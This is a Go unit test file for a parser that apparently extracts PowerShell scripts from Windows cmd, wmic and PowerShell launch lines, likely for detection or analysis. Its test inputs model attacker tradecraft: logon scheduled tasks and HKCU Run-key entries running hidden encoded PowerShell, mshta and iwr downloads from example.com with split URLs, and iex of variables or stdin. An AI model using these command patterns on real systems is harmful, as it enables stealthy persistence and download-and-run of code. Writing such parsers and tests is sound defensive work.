package launch

import (
	"slices"
	"testing"
)

type openCase struct {
	in            string
	kind          string
	scripts, rest []string
}

func checkOpen(t *testing.T, cases []openCase) {
	t.Helper()
	for _, c := range cases {
		r, ok := Open(c.in)
		if !ok || r.Kind != c.kind || !slices.Equal(r.Scripts, c.scripts) || !slices.Equal(r.Rest, c.rest) {
			t.Errorf("Open(%q)\n got %v %q scripts %q rest %q\nwant %q scripts %q rest %q", c.in, ok, r.Kind, r.Scripts, r.Rest, c.kind, c.scripts, c.rest)
		}
	}
}

type list = []string

// What a line holds besides its scripts is in Rest, a command each.
func TestOpenRest(t *testing.T) {
	b := enc("Get-Date")
	checkOpen(t, []openCase{
		{`powershell -c Get-Date`, "ps", list{"Get-Date"}, nil},
		{`cmd /c "schtasks /create /sc onlogon /tn U /tr "powershell -w hidden -enc ` + b + `" /f & powershell -c Start-ScheduledTask U"`, "cmd",
			list{"Start-ScheduledTask U"}, list{`schtasks /create /sc onlogon /tn U /tr "powershell -w hidden -enc ` + b + `" /f`}},
		{`cmd /c "reg add HKCU\Run /d "powershell -enc ` + b + `" /f & powershell -c Get-Host"`, "cmd",
			list{"Get-Host"}, list{`reg add HKCU\Run /d "powershell -enc ` + b + `" /f`}},
		{`cmd /c "echo powershell -enc ` + b + ` > a.bat & powershell -c .\a.bat"`, "cmd",
			list{`.\a.bat`}, list{`echo powershell -enc ` + b + ` > a.bat`}},
		{`cmd /c "if not exist x powershell -enc ` + b + ` & powershell -c Get-Host"`, "cmd",
			list{"Get-Host"}, list{`if not exist x powershell -enc ` + b}},
		{`cmd /c "powershell -c Get-Date & mshta ('ht'+'tp://example.com/2')"`, "cmd", list{"Get-Date"}, list{`mshta ('ht'+'tp://example.com/2')`}},
		{`cmd /c "set u=('ht'+'tp://example.com/3')& powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`set u=('ht'+'tp://example.com/3')`}},
		{`cmd /c "powershell -c Get-Date & rem x & powershell -enc ` + b + `"`, "cmd", list{"Get-Date"}, list{`rem x & powershell -enc ` + b}},
		{`cmd /c "powershell -File a.ps1 -Data ('a'+'b') & powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`powershell -File a.ps1 -Data ('a'+'b')`}},
		{`cmd /c "cmd /c (cd ^x^& dir) & powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`cd x`, `dir`}},
		{`cmd /c "wmic process call create "calc ('a'+'b')" & powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`wmic process call create "calc ('a'+'b')"`}},
		{`wmic process call create "powershell -c Get-Date", "C:\a"`, "wmic", list{"Get-Date"}, list{`"C:\a"`}},
		{`powershell -enc ` + b + ` -x ('a'+'b')`, "ps", list{"-enc " + b}, list{`-x ('a'+'b')`}},
		// What a script carries is not told twice.
		{`cmd /c "set x=Get-Date&& set y=1&& powershell iex $env:x"`, "var", list{"Get-Date"}, list{`set y=1`}},
		{`cmd /c "set x=http://example.com/&& powershell -c iwr $env:x"`, "cmd", list{`iwr $env:x`}, list{`set x=http://example.com/`}},
		{`cmd /c "set x=Get-Date&& call powershell -c %x%"`, "cmd", list{"Get-Date"}, nil},
		{`cmd /c "echo Get-Date | powershell -"`, "stdin", list{"Get-Date"}, nil},
		{`cmd /c "echo a | powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{"echo a"}},
		{`cmd /c "echo Get-Date | findstr a | powershell -c Get-Host"`, "cmd", list{"Get-Host"}, list{"echo Get-Date", "findstr a"}},
	})
}

// Two processes share no variables: their scripts are not one text.
func TestOpenSeparateProcesses(t *testing.T) {
	a, b := enc("Get-Date"), enc("Get-Host")
	checkOpen(t, []openCase{
		{`cmd /c "powershell -c $x='Write-Host a' & powershell -c iex $x"`, "cmd", list{`$x='Write-Host a'`, `iex $x`}, nil},
		{`cmd /c "powershell -enc ` + a + ` & powershell -enc ` + b + `"`, "cmd", list{"-enc " + a, "-enc " + b}, nil},
		{`cmd /c "powershell -c 'a' & (powershell -enc ` + b + `)"`, "cmd", list{"'a'", "-enc " + b}, nil},
	})
}

// Code that runs a variable or its input may do more than that.
func TestOpenOtherStatements(t *testing.T) {
	checkOpen(t, []openCase{
		{`cmd /c "set x=Write-Host a&& powershell iex $env:x; iwr ('ht'+'tp://example.com/2')"`, "var",
			list{`Write-Host a`}, list{`iex $env:x; iwr ('ht'+'tp://example.com/2')`}},
		{`cmd /c "set x=Write-Host a&& powershell iwr http://example.com/z -o z.exe; iex $env:x"`, "cmd",
			list{`iwr http://example.com/z -o z.exe; iex $env:x`}, list{`set x=Write-Host a`}}, // what iwr does to $env:x is not known
		{`cmd /c "echo Write-Host a | powershell -c iex $input; Start-Process ('c'+'alc')"`, "stdin",
			list{`Write-Host a`}, list{`iex $input; Start-Process ('c'+'alc')`}},
		{`cmd /c "set x=Write-Host a&& powershell iex $env:x"`, "var", list{`Write-Host a`}, nil},
		{`cmd /c "echo Write-Host a | powershell -c iex $input"`, "stdin", list{`Write-Host a`}, nil},
	})
}
